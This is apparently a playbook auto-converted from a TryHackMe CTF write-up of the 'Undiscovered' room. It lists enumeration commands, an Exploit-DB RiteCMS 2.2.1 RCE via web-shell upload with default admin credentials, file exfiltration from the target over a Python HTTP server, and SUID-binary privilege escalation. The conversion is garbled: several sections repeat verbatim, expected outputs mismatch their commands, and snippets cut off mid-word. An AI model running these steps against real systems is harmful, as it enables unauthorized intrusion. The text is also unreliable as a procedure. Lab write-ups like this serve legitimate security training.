---
id: challenge-undiscovered-afa552
name: Undiscovered
description: Welcome to my another writeup! In this TryHackMe Undiscovered room, you'll learn: Subdomain enumeration, Remote Code Execution (RCE) via file upload and more! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★☆☆☆☆☆☆☆
category: web
triggers: [undiscovered, file_upload, tryhackme]
tools: [ffuf, feroxbuster, dirb, curl, wget, netcat, socat, python, strings, file, hydra]
artifacts: [.txt, .so]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-1760dceec8be
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [ghidra]
---
# Undiscovered

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-1760dceec8be.json` (`TECH-3BD603F58DC7595F`)
**Source validation:** `imported`

## When to use

- Undiscovered
- file_upload
- TryHackMe

## Steps

### 1. Service Enumeration

As usual, scan the machine for open ports via rustscan! Rustscan: According to rustscan result, we have 5 ports are opened: Open Ports | Service 22 | OpenSSH 7.2p2 Ubuntu 80 | Apache httpd 2.4.18 111 | RPCBind 2049,45828 | NFS

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# export RHOSTS={target_ip} ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# rustscan --ulimit 5000 -b 4500 -t 2000 --range 1-65535 $RHOSTS -- -sC -sV -oN rustscan/rustscan.txt [...] PORT STATE SERVICE REASON VERSION 22/tcp open ssh syn-ack ttl 63 OpenSSH 7.2p2 Ubuntu 4ubuntu2.10 (Ubuntu Linux; protocol 2.0) | ssh-hostkey: | 2048 c476814950bb6f4f0615cc088801b8f0 (RSA) | ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQC0m4DmvKkWm3OoELtyKxq4G9yM29DEggmEsfKv2f

### 2. NFS on Port 2049

Show mounted share directory: Hmm... Nothing?

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# showmount -e $RHOSTS clnt_create: RPC: Program not registered

### 3. HTTP on Port 80

Adding a new host to /etc/hosts: Home page: It seems empty. Let's use feroxbuster to enumerate hidden directories and files: We can also use ffuf to fuzz subdomains: Let's add them to /etc/hosts: manager.undiscovered.thm: deliver.undiscovered.thm: newsite.undiscovered.thm: Hmm... In http://undiscovered.thm/, we saw: The path should be the darker one... That means deliver.undiscovered.thm is the current path? Also, that subdomain has a favicon: Let's enumerate this subdomain! Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# echo "$RHOSTS undiscovered.thm" >> /etc/hosts

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# feroxbuster -u http://undiscovered.thm -w /usr/share/wordlists/dirb/big.txt -t 50 -x txt php html -o ferox.txt [...] 200 GET 30l 48w 355c http://undiscovered.thm/index.php [...] ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://undiscovered.thm -H "Host: FUZZ.undiscovered.thm" -fw 18 [...] manager [Status: 200, Size: 4584, Words: 385, Lines: 69, Duration: 228m

### 4. Initial Foothold

In the home page, we see RiteCMS, and it's version is 2.2.1. Let's use searchsploit to search Exploit-DB offline exploits! Looks like this version of RiteCMS is vulnerable to Remote Code Execution (RCE). However, it requires authentication. Let's mirror 48636.txt: 48636.txt: So, the exploit steps are: 1. Login as admin in http://(HOST)/cms/ (Default credentials are admin:admin) 2. Upload PHP web shell in "Filemanager" 3. Uploaded web shell will be at http://(HOST)/media/(FILE-NAME).php Basically Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# searchsploit ritecms 2.2.1 --------------------------------------------------------------------- --------------------------------- Exploit Title | Path --------------------------------------------------------------------- --------------------------------- RiteCMS 2.2.1 - Authenticated Remote Code Execution | php/webapps/48636.txt RiteCMS 2.2.1 - Remote Code Execution (Authenticated) | php/webapps/48915.py -------------------

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# searchsploit -m 48636 ... # Exploit Title: RiteCMS 2.2.1 - Authenticated Remote Code Execution # Date: 2020-07-03 # Exploit Author: Enes Özeser # Vendor Homepage: http://ritecms.com/ # Version: 2.2.1 # Tested on: Linux # CVE: CVE-2020-23934 1- Go to following url. >> http://(HOST)/cms/ 2- Default username and password is admin:admin. We must know login credentials. 3- Go to "Filemanager" and press "Upload file" button. 4- Choose your php web shel

### 5. Initial Foothold (command 2)

In the home page, we see RiteCMS, and it's version is 2.2.1. Let's use searchsploit to search Exploit-DB offline exploits! Looks like this version of RiteCMS is vulnerable to Remote Code Execution (RCE). However, it requires authentication. Let's mirror 48636.txt: 48636.txt: So, the exploit steps are: 1. Login as admin in http://(HOST)/cms/ (Default credentials are admin:admin) 2. Upload PHP web shell in "Filemanager" 3. Uploaded web shell will be at http://(HOST)/media/(FILE-NAME).php Basically

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# searchsploit -m 48636 ... # Exploit Title: RiteCMS 2.2.1 - Authenticated Remote Code Execution # Date: 2020-07-03 # Exploit Author: Enes Özeser # Vendor Homepage: http://ritecms.com/ # Version: 2.2.1 # Tested on: Linux # CVE: CVE-2020-23934 1- Go to following url. >> http://(HOST)/cms/ 2- Default username and password is admin:admin. We must know login credentials. 3- Go to "Filemanager" and press "Upload file" button. 4- Choose your php web shel

### 6. Initial Foothold (command 3)

In the home page, we see RiteCMS, and it's version is 2.2.1. Let's use searchsploit to search Exploit-DB offline exploits! Looks like this version of RiteCMS is vulnerable to Remote Code Execution (RCE). However, it requires authentication. Let's mirror 48636.txt: 48636.txt: So, the exploit steps are: 1. Login as admin in http://(HOST)/cms/ (Default credentials are admin:admin) 2. Upload PHP web shell in "Filemanager" 3. Uploaded web shell will be at http://(HOST)/media/(FILE-NAME).php Basically Documented artifact: ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# echo '' > webshell.php

**Expected:** ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# searchsploit -m 48636 ... # Exploit Title: RiteCMS 2.2.1 - Authenticated Remote Code Execution # Date: 2020-07-03 # Exploit Author: Enes Özeser # Vendor Homepage: http://ritecms.com/ # Version: 2.2.1 # Tested on: Linux # CVE: CVE-2020-23934 1- Go to following url. >> http://(HOST)/cms/ 2- Default username and password is admin:admin. We must know login credentials. 3- Go to "Filemanager" and press "Upload file" button. 4- Choose your php web shel

### 7. www-data to william

Let's do some basic enumeration! SUID binaries: System users: Found 2 system users: leonard and william Found SQLite database file: Let's transfer it: Read all data from it: Nothing useful. Kernel version: Capabilities: The /usr/bin/vim.basic has set UID Capability! But it's owned by root and group developer. So, www-data couldn't execute it. LinPEAS: As you can see, user leonard has a group called develoepr. Also, there is a NFS share mounted in /home/william. Hmm... Let's try to mount that NFS Documented artifact: www-data@undiscovered:/var/www/deliver.undiscovered.thm/media$ find / -perm -4000 2>/dev/null /bin/ping6 /bin/fusermount /bin/umount /bin/ping /bin/su /bin/mount /sbin/mount.nfs /usr/bin/chfn /usr/bin/at /usr/bin/newgrp /usr/bin/newgidmap /usr/bin/chsh /usr/bin/pkexec /usr/bin/gpasswd /usr/bin/newuidmap /usr/bin/passwd /usr/bin/sudo /usr/lib/dbus-1.0/dbus-daemon-launch-helper /usr/lib/policykit-1/polkit-agent-helper-1 /usr/lib/openssh/ssh-keysign /usr/lib/eject/dmcrypt-get-

**Expected:** www-data@undiscovered:/var/www/deliver.undiscovered.thm/media$ cat /etc/passwd | grep '/bin/bash' root:x:0:0:root:/root:/bin/bash william:x:3003:3003::/home/william:/bin/bash leonard:x:1002:1002::/home/leonard:/bin/bash ... www-data@undiscovered:/var/www/deliver.undiscovered.thm/media$ ls -lah /home total 16K drwxr-xr-x 4 root root 4.0K Sep 4 2020 . drwxr-xr-x 25 root root 4.0K Sep 4 2020 .. drwxr-x--- 5 leonard leonard 4.0K Sep 9 2020 leonard drwxr-x--- 4 william william 4.0K Sep 10 2020 willia

### 8. www-data to william (command 2)

Let's do some basic enumeration! SUID binaries: System users: Found 2 system users: leonard and william Found SQLite database file: Let's transfer it: Read all data from it: Nothing useful. Kernel version: Capabilities: The /usr/bin/vim.basic has set UID Capability! But it's owned by root and group developer. So, www-data couldn't execute it. LinPEAS: As you can see, user leonard has a group called develoepr. Also, there is a NFS share mounted in /home/william. Hmm... Let's try to mount that NFS Documented artifact: www-data@undiscovered:/var/www/deliver.undiscovered.thm/data$ python3 -m http.server 8000 Serving HTTP on 0.0.0.0 port 8000 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# wget http://$RHOSTS:8000/userdata

**Expected:** www-data@undiscovered:/var/www/deliver.undiscovered.thm/media$ cat /etc/passwd | grep '/bin/bash' root:x:0:0:root:/root:/bin/bash william:x:3003:3003::/home/william:/bin/bash leonard:x:1002:1002::/home/leonard:/bin/bash ... www-data@undiscovered:/var/www/deliver.undiscovered.thm/media$ ls -lah /home total 16K drwxr-xr-x 4 root root 4.0K Sep 4 2020 . drwxr-xr-x 25 root root 4.0K Sep 4 2020 .. drwxr-x--- 5 leonard leonard 4.0K Sep 9 2020 leonard drwxr-x--- 4 william william 4.0K Sep 10 2020 willia

### 9. www-data to william (command 3)

Let's do some basic enumeration! SUID binaries: System users: Found 2 system users: leonard and william Found SQLite database file: Let's transfer it: Read all data from it: Nothing useful. Kernel version: Capabilities: The /usr/bin/vim.basic has set UID Capability! But it's owned by root and group developer. So, www-data couldn't execute it. LinPEAS: As you can see, user leonard has a group called develoepr. Also, there is a NFS share mounted in /home/william. Hmm... Let's try to mount that NFS Documented artifact: www-data@undiscovered:/var/www/deliver.undiscovered.thm/data$ getcap -r / 2>/dev/null /usr/bin/mtr = cap_net_raw+ep /usr/bin/systemd-detect-virt = cap_dac_override,cap_sys_ptrace+ep /usr/bin/traceroute6.iputils = cap_net_raw+ep /usr/bin/vim.basic = cap_setuid+ep

**Expected:** www-data@undiscovered:/var/www/deliver.undiscovered.thm/media$ cat /etc/passwd | grep '/bin/bash' root:x:0:0:root:/root:/bin/bash william:x:3003:3003::/home/william:/bin/bash leonard:x:1002:1002::/home/leonard:/bin/bash ... www-data@undiscovered:/var/www/deliver.undiscovered.thm/media$ ls -lah /home total 16K drwxr-xr-x 4 root root 4.0K Sep 4 2020 . drwxr-xr-x 25 root root 4.0K Sep 4 2020 .. drwxr-x--- 5 leonard leonard 4.0K Sep 9 2020 leonard drwxr-x--- 4 william william 4.0K Sep 10 2020 willia

### 10. william to leonard

In here, we see 2 interesting files: admin.sh, script. admin.sh: script: script is ELF 64-bit LSB executable, and it has SUID sticky bit, which means we can execute that file as the file owner (leonard). Let's use strings to list all the strings in that binary: Looks like it's running /bin/cat ./admin.sh? Let's reverse enigineering it via ghidra: Function main(): Let's break it down: If no parameter is given, then run ./admin.sh If parameter is set, then sets real and effective user IDs to 1002

```bash
#!/bin/sh

    echo "[i] Start Admin Area!"
    echo "[i] Make sure to keep this script safe from anyone else!"

    exit 0
```

**Expected:** william@undiscovered:~$ ls -lah total 52K drwxr-x--- 5 william william 4.0K Dec 31 15:31 . drwxr-xr-x 4 root root 4.0K Sep 4 2020 .. -rwxr-xr-x 1 root root 128 Sep 4 2020 admin.sh -rw------- 1 root root 0 Sep 9 2020 .bash_history -rw-r--r-- 1 william william 3.7K Sep 4 2020 .bashrc drwx------ 2 william william 4.0K Sep 4 2020 .cache drwxrwxr-x 2 william william 4.0K Sep 4 2020 .nano -rw-r--r-- 1 william william 43 Sep 4 2020 .profile -rwsrwsr-x 1 leonard leonard 8.6K Sep 4 2020 script drwxr-xr-x

### 11. william to leonard (command 2)

In here, we see 2 interesting files: admin.sh, script. admin.sh: script: script is ELF 64-bit LSB executable, and it has SUID sticky bit, which means we can execute that file as the file owner (leonard). Let's use strings to list all the strings in that binary: Looks like it's running /bin/cat ./admin.sh? Let's reverse enigineering it via ghidra: Function main(): Let's break it down: If no parameter is given, then run ./admin.sh If parameter is set, then sets real and effective user IDs to 1002 Documented artifact: william@undiscovered:~$ file script script: setuid, setgid ELF 64-bit LSB executable, x86-64, version 1 (SYSV), dynamically linked, interpreter /lib64/ld-linux-x86-64.so.2, for GNU/Linux 2.6.32, BuildID[sha1]=6e324a50ee883a60b395cdd1c6a64f96e6546736, not stripped

**Expected:** william@undiscovered:~$ ls -lah total 52K drwxr-x--- 5 william william 4.0K Dec 31 15:31 . drwxr-xr-x 4 root root 4.0K Sep 4 2020 .. -rwxr-xr-x 1 root root 128 Sep 4 2020 admin.sh -rw------- 1 root root 0 Sep 9 2020 .bash_history -rw-r--r-- 1 william william 3.7K Sep 4 2020 .bashrc drwx------ 2 william william 4.0K Sep 4 2020 .cache drwxrwxr-x 2 william william 4.0K Sep 4 2020 .nano -rw-r--r-- 1 william william 43 Sep 4 2020 .profile -rwsrwsr-x 1 leonard leonard 8.6K Sep 4 2020 script drwxr-xr-x

### 12. william to leonard (command 3)

In here, we see 2 interesting files: admin.sh, script. admin.sh: script: script is ELF 64-bit LSB executable, and it has SUID sticky bit, which means we can execute that file as the file owner (leonard). Let's use strings to list all the strings in that binary: Looks like it's running /bin/cat ./admin.sh? Let's reverse enigineering it via ghidra: Function main(): Let's break it down: If no parameter is given, then run ./admin.sh If parameter is set, then sets real and effective user IDs to 1002 Documented artifact: william@undiscovered:~$ python3 -m http.server 8000 Serving HTTP on 0.0.0.0 port 8000 ... ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# wget http://$RHOSTS:8000/script ┌──(root🌸siunam)-[~/ctf/thm/ctf/Undiscovered] └─# ghidra

**Expected:** william@undiscovered:~$ ls -lah total 52K drwxr-x--- 5 william william 4.0K Dec 31 15:31 . drwxr-xr-x 4 root root 4.0K Sep 4 2020 .. -rwxr-xr-x 1 root root 128 Sep 4 2020 admin.sh -rw------- 1 root root 0 Sep 9 2020 .bash_history -rw-r--r-- 1 william william 3.7K Sep 4 2020 .bashrc drwx------ 2 william william 4.0K Sep 4 2020 .cache drwxrwxr-x 2 william william 4.0K Sep 4 2020 .nano -rw-r--r-- 1 william william 43 Sep 4 2020 .profile -rwsrwsr-x 1 leonard leonard 8.6K Sep 4 2020 script drwxr-xr-x

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
